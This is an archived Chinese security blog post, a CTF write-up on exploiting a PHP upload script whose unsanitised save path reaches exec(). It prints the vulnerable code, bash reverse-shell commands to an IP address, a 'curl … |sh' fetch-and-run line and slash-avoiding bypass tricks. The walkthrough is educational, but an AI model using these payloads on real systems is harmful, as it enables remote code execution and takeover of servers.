---
title: 每日一问：记一次命令注入RCE | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/command-inject-ctf
published_at: '2020-07-10'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- 渗透测试
- CTF
summary: 在qq群里提出了一个每日一问的活动，目的是拓展渗透实战思路，问题不限于渗透、审计、红队、逆向。这篇文章是昨天晚上临时由实战环境改的一个CTF题。
license: 版权归原作者所有
content_hash: sha256:65b91954b9f434eab393817abef45c1cec28f2a8e453f0b60695dc5510cb4e50
---

> **原文标题**：每日一问：记一次命令注入RCE | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/command-inject-ctf>
> **发布日期**：2020-07-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# 每日一问：记一次命令注入RCE

在qq群里提出了一个每日一问的活动，目的是拓展渗透实战思路，问题不限于渗透、审计、红队、逆向。这篇文章是昨天晚上临时由实战环境改的一个CTF题。

Y4er2020年7月10日3 分钟阅读

[#渗透测试](/tags/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)[#CTF](/tags/CTF/)

文章目录

[题目](#题目)[题解思路](#题解思路)[上帝视角](#上帝视角)

在qq群里提出了一个**每日一问**的活动，目的是拓展渗透实战思路，问题不限于渗透、审计、红队、逆向。这篇文章是昨天晚上临时由实战环境改的一个CTF题。

## 题目

模拟真实环境在群里出了一道CTF题当作**每日一问**，代码形如：

```php
<?php
header('Content-Type: text/html; charset=utf-8');
error_reporting(0);
$upload_dir = 'uploads/';
$isFfmpeg = isset($_POST['isFfmpeg']) ? (boolean)($_POST['isFfmpeg']) : false;
$save = isset($_POST['save']) ? $upload_dir . $_POST['save'] : false;
$filename = isset($_FILES['filename']) ? $_FILES['filename']['name'] : false;
if ($isFfmpeg && isset($_FILES)) {
    if ($filename && $save && $_FILES['filename']["type"] == 'video/blob') {
        if (move_uploaded_file($_FILES['filename']["tmp_name"], $save)) {
            $last_line = exec("ffmpeg -i " . $save . " -hide_banner");
           // echo 'success';
        } else {
            //echo 'error';
            unlink($save);
            unlink($_FILES['filename']['tmp_name']);
        }
    }
} else {
    show_source(__FILE__);
}
```

环境是oneinstack的集成环境，网站目录位于`/data/wwwroot/default/index.php`，index.php是root权限写入的。

## 题解思路

php文件很明确可以看出来两个洞：

1. 任意文件上传
2. 命令注入

首先尝试任意文件上传，直接怼上去shell试试，构造请求包：

![image.png](./images/01.webp)

访问 <http://123.57.223.30/uploads/aa.php> 报404，直接访问 <http://123.57.223.30/uploads/> 没有这个目录，分析之后发现是`move_uploaded_file`的问题，当不存在uploads目录时会走else分支。

尝试跨目录`../`，shell应该在 <http://123.57.223.30/aa.php> 访问发现还是404。全站应该没有写入权限。只能走命令注入这条路了。

命令注入的关键点在于`move_uploaded_file`，首先找可写目录，比如`/tmp/`，因为不知道当前的绝对路径，我们可以用尽可能多的`../`跨到tmp，形如：

![image.png](./images/02.webp)

确实可行

![image.png](./images/03.webp)

这样走到exec之后注入，dnslog带外

![image.png](./images/04.webp)

![image.png](./images/05.webp)

这个时候上传的文件名为

![image.png](./images/06.webp)

尝试常规的bash反弹shell

```
bash -i >& /dev/tcp/ip/8080 0>&1
```

发包后没收到shell，因为`/`的问题，在`move_uploaded_file`的时候会报错，走不到exec()。

这个时候就是体现姿势的时候了。群友给了几个姿势

```bash
/../../../../../tmp/xx;curl 10.10.10.10 |sh ;
../../../../../../tmp/asdfasd.sh;bash $(php -r "print(chr(47));")tmp$(php -r "print(chr(47));")a.sh;
/../../../../../tmp/xx;bash -i >& ${PWD:0:1}dev${PWD:0:1}tcp${PWD:0:1}123.57.223.30${PWD:0:1}8080 0>&1;
echo `echo Lwo=|base64 -d`tmp
```

1. curl的原理是直接通过管道符执行curl的结果
2. 先传一

![image.png](./images/07.webp)

![image.png](./images/08.webp)

## 上帝视角

主要就是命令注入和`move_uploaded_file`在Linux下的绕过。回过头看Linux权限问题

![image.png](./images/09.webp)

index.php为root所属，其他用户只有读权限，不可写。完美复现实战中碰到的苛刻环境，利用还算简单，重点是通过bash配合其他命令进行绕过特殊字符串。

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Weblogic CVE-2020-14645**](/posts/weblogic-cve-2020-14645/)

[下一篇 →**渗透经验分享之文件操作漏洞拓展**](/posts/pentest-idea-sharing-file/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年6月23日5 分钟阅读

## [渗透经验分享之文件操作漏洞拓展](/posts/pentest-idea-sharing-file/)

上文分享了注入相关的东西，注入也可以对文件进行操作，本文是对文件操作漏洞的拓展。

[#渗透测试](/tags/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)[#getshell](/tags/getshell/)

[→](/posts/pentest-idea-sharing-file/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年5月9日2 分钟阅读

## [Win10利用应用商店WSReset.exe进行bypassuac](/posts/win10-wsreset-bypassuac/)

在我自己测试的过程中因为WSReset.exe启动过慢的情况出现了多次复现不成功，建议把powershell脚本去掉后面的清空注册表，避免WSReset运行时找不到注册表，不过记得手动清除。

[#bypassuac](/tags/bypassuac/)[#渗透测试](/tags/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

[→](/posts/win10-wsreset-bypassuac/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)
